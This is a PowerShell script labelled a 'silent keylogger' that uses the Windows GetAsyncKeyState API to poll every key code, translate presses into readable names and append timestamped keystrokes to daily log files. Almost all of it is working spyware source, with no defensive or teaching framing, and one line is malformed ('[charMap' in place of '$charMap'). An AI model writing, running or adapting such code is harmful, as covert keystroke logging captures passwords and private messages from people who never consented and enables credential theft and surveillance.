# keylogger.ps1 - Silent keylogger
# Logs all keystrokes to daily log files

$config = Get-Content "$PSScriptRoot\config.json" | ConvertFrom-Json
$interval = $config.keylog_interval
$logDir = "$PSScriptRoot\logs"

Add-Type @"
using System;
using System.Runtime.InteropServices;
using System.Windows.Forms;

public class Keylogger {
    [DllImport("user32.dll")]
    public static extern short GetAsyncKeyState(int vKey);

    public static string GetKeyState(int vKey) {
        short state = GetAsyncKeyState(vKey);
        if ((state & 0x8000) != 0) return "1";
        return "0";
    }
}
"@

# Key mapping for readable output
$keyMap = @{
    8 = "BACKSPACE"
    9 = "TAB"
    13 = "ENTER"
    16 = "SHIFT"
    17 = "CTRL"
    20 = "CAPSLOCK"
    27 = "ESC"
    32 = "SPACE"
    33 = "PGUP"
    34 = "PGDN"
    35 = "END"
    36 = "HOME"
    37 = "LEFT"
    38 = "UP"
    39 = "RIGHT"
    40 = "DOWN"
    45 = "INSERT"
    46 = "DELETE"
    91 = "LWIN"
    92 = "RWIN"
    93 = "APPS"
    96 = "NUM0"
    97 = "NUM1"
    98 = "NUM2"
    99 = "NUM3"
    100 = "NUM4"
    101 = "NUM5"
    102 = "NUM6"
    103 = "NUM7"
    104 = "NUM8"
    105 = "NUM9"
    106 = "MULTIPLY"
    107 = "ADD"
    109 = "SUBTRACT"
    110 = "DECIMAL"
    111 = "DIVIDE"
    112 = "F1"
    113 = "F2"
    114 = "F3"
    115 = "F4"
    116 = "F5"
    117 = "F6"
    118 = "F7"
    119 = "F8"
    120 = "F9"
    121 = "F10"
    122 = "F11"
    123 = "F12"
    144 = "NUMLOCK"
    145 = "SCROLLLOCK"
    186 = "SEMICOLON"
    187 = "EQUALS"
    188 = "COMMA"
    189 = "MINUS"
    190 = "PERIOD"
    191 = "SLASH"
    192 = "GRAVE"
    219 = "LBRACKET"
    220 = "BACKSLASH"
    221 = "RBRACKET"
    222 = "QUOTE"
}

# Character mapping for regular keys
[charMap = @{}
for ($i = 65; $i -le 90; $i++) {
    $charMap[$i] = [char]$i
}
for ($i = 48; $i -le 57; $i++) {
    $charMap[$i] = [char]$i
}
for ($i = 96; $i -le 105; $i++) {
    $charMap[$i] = [char]($i - 96 + 48)
}

$currentLog = ""
$lastFlush = Get-Date

while ($true) {
    $keysDown = @()

    # Check all virtual key codes
    for ($i = 1; $i -le 254; $i++) {
        $state = [Keylogger]::GetKeyState($i)
        if ($state -eq "1") {
            if ($keyMap.ContainsKey($i)) {
                $keysDown += $keyMap[$i]
            } elseif ($charMap.ContainsKey($i)) {
                $keysDown += $charMap[$i]
            }
        }
    }

    if ($keysDown.Count -gt 0) {
        $line = "[$(Get-Date -Format 'HH:mm:ss')] " + ($keysDown -join "+")
        $currentLog += $line + "`n"
    }

    # Flush to file periodically
    if (((Get-Date) - $lastFlush).TotalSeconds -ge $interval) {
        $logFile = "$logDir\keys_$(Get-Date -Format 'yyyyMMdd').log"
        Add-Content -Path $logFile -Value $currentLog
        $currentLog = ""
        $lastFlush = Get-Date
    }

    Start-Sleep -Milliseconds 100
}